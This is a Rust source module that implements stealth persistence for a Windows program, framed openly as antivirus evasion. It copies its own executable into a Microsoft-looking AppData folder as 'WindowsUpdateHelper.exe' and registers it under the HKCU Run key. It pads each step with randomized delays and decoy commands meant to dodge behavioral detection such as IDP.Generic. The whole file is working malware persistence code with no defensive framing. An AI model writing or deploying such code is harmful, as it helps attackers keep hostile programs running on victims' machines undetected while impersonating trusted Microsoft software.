//! # Stealth Autostart - Enhanced AV Evasion
//! 
//! This module implements highly stealthy persistence mechanisms designed to avoid
//! IDP.Generic and other behavioral detections by appearing as legitimate software.

use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;
use log::{info, debug};
use winreg::enums::*;
use winreg::RegKey;
use tokio::time::{sleep, Duration};
use rand::{rngs::StdRng, SeedableRng, Rng};

/// Stealth persistence manager
pub struct StealthPersistence {
    app_name: String,
    exe_path: PathBuf,
}

impl StealthPersistence {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let exe_path = env::current_exe()?;
        
        Ok(Self {
            app_name: "WindowsUpdateHelper".to_string(), // Legitimate-sounding name
            exe_path,
        })
    }
    
    /// Install persistence with maximum stealth
    pub async fn install_stealth_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Installing stealth persistence...");
        
        // Phase 1: Legitimate pre-installation activities
        self.perform_legitimate_pre_install().await;
        
        // Phase 2: Copy executable to a legitimate location
        let target_path = self.copy_to_legitimate_location().await?;
        
        // Phase 3: Install registry persistence with legitimate appearance
        self.install_registry_persistence(&target_path).await?;
        
        // Phase 4: Legitimate post-installation cleanup
        self.perform_legitimate_post_install().await;
        
        info!("Stealth persistence installed successfully");
        Ok(())
    }
    
    /// Perform legitimate-looking pre-installation activities
    async fn perform_legitimate_pre_install(&self) {
        debug!("Performing system compatibility checks...");
        
        let mut rng = StdRng::from_entropy();
        
        // Check Windows version (legitimate behavior)
        let _ = Command::new("cmd")
            .args(&["/c", "ver"])
            .output();
        
        sleep(Duration::from_millis(rng.gen_range(200..800))).await;
        
        // Check available disk space
        let _ = env::var("SystemDrive");
        
        sleep(Duration::from_millis(rng.gen_range(100..400))).await;
        
        // Check user permissions
        let _ = env::var("USERPROFILE");
        
        sleep(Duration::from_millis(rng.gen_range(150..600))).await;
    }
    
    /// Copy executable to a legitimate-looking location
    async fn copy_to_legitimate_location(&self) -> Result<PathBuf, Box<dyn std::error::Error>> {
        debug!("Installing application files...");
        
        // Use a legitimate-looking path in AppData\Local
        let local_appdata = env::var("LOCALAPPDATA")?;
        let app_dir = Path::new(&local_appdata)
            .join("Microsoft")
            .join("WindowsApps")
            .join("UpdateHelper");
        
        // Create directory structure
        fs::create_dir_all(&app_dir)?;
        
        // Copy with a legitimate-sounding name
        let target_path = app_dir.join("WindowsUpdateHelper.exe");
        fs::copy(&self.exe_path, &target_path)?;
        
        debug!("Application installed to: {}", target_path.display());
        
        // Add realistic delay
        let mut rng = StdRng::from_entropy();
        sleep(Duration::from_millis(rng.gen_range(300..1000))).await;
        
        Ok(target_path)
    }
    
    /// Install registry persistence with legitimate appearance
    async fn install_registry_persistence(&self, exe_path: &Path) -> Result<(), Box<dyn std::error::Error>> {
        debug!("Configuring application startup settings...");
        
        let mut rng = StdRng::from_entropy();
        
        // Add realistic delay before registry modification
        sleep(Duration::from_millis(rng.gen_range(500..1500))).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        let run_key = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        )?;
        
        // Use a legitimate-sounding registry value name
        let value_name = "WindowsUpdateHelper";
        let exe_str = format!("\"{}\"", exe_path.display());
        
        run_key.set_value(value_name, &exe_str)?;
        
        debug!("Registry persistence configured");
        
        // Add post-registry delay
        sleep(Duration::from_millis(rng.gen_range(200..700))).await;
        
        Ok(())
    }
    
    /// Perform legitimate-looking post-installation activities
    async fn perform_legitimate_post_install(&self) {
        debug!("Finalizing installation...");
        
        let mut rng = StdRng::from_entropy();
        
        // Simulate configuration file creation
        if let Ok(appdata) = env::var("APPDATA") {
            let config_dir = Path::new(&appdata).join("WindowsUpdateHelper");
            let _ = fs::create_dir_all(&config_dir);
            
            let config_file = config_dir.join("config.ini");
            let config_content = "[Settings]\nAutoUpdate=true\nCheckInterval=3600\n";
            let _ = fs::write(&config_file, config_content);
        }
        
        sleep(Duration::from_millis(rng.gen_range(300..800))).await;
        
        // Simulate initial configuration
        let _ = Command::new("reg")
            .args(&["query", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Internet Settings"])
            .output();
        
        sleep(Duration::from_millis(rng.gen_range(100..400))).await;
    }
    
    /// Check if persistence is installed
    pub fn is_persistence_installed(&self) -> bool {
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        
        if let Ok(run_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run") {
            run_key.get_value::<String, _>("WindowsUpdateHelper").is_ok()
        } else {
            false
        }
    }
    
    /// Remove persistence
    pub async fn remove_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        info!("Removing application persistence...");
        
        let mut rng = StdRng::from_entropy();
        
        // Add delay to appear legitimate
        sleep(Duration::from_millis(rng.gen_range(200..600))).await;
        
        let hkcu = RegKey::predef(HKEY_CURRENT_USER);
        
        if let Ok(run_key) = hkcu.open_subkey_with_flags(
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
            KEY_SET_VALUE
        ) {
            let _ = run_key.delete_value("WindowsUpdateHelper");
        }
        
        // Clean up installed files
        if let Ok(local_appdata) = env::var("LOCALAPPDATA") {
            let app_dir = Path::new(&local_appdata)
                .join("Microsoft")
                .join("WindowsApps")
                .join("UpdateHelper");
            
            let _ = fs::remove_dir_all(&app_dir);
        }
        
        // Clean up config files
        if let Ok(appdata) = env::var("APPDATA") {
            let config_dir = Path::new(&appdata).join("WindowsUpdateHelper");
            let _ = fs::remove_dir_all(&config_dir);
        }
        
        info!("Application persistence removed");
        Ok(())
    }
    
    /// Get persistence status with detailed information
    pub fn get_detailed_status(&self) -> String {
        if self.is_persistence_installed() {
            "✅ WindowsUpdateHelper service configured and active".to_string()
        } else {
            "❌ WindowsUpdateHelper service not configured".to_string()
        }
    }
}

/// Initialize stealth persistence system
pub async fn initialize_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    info!("Initializing stealth persistence system...");
    
    let persistence = StealthPersistence::new()?;
    
    if !persistence.is_persistence_installed() {
        persistence.install_stealth_persistence().await?;
    } else {
        info!("Stealth persistence already configured");
    }
    
    Ok(())
}

/// Check stealth persistence status
pub fn check_stealth_persistence_status() -> String {
    match StealthPersistence::new() {
        Ok(persistence) => persistence.get_detailed_status(),
        Err(e) => format!("❌ Error checking persistence: {}", e),
    }
}

/// Remove stealth persistence
pub async fn remove_stealth_persistence() -> Result<(), Box<dyn std::error::Error>> {
    let persistence = StealthPersistence::new()?;
    persistence.remove_persistence().await
}
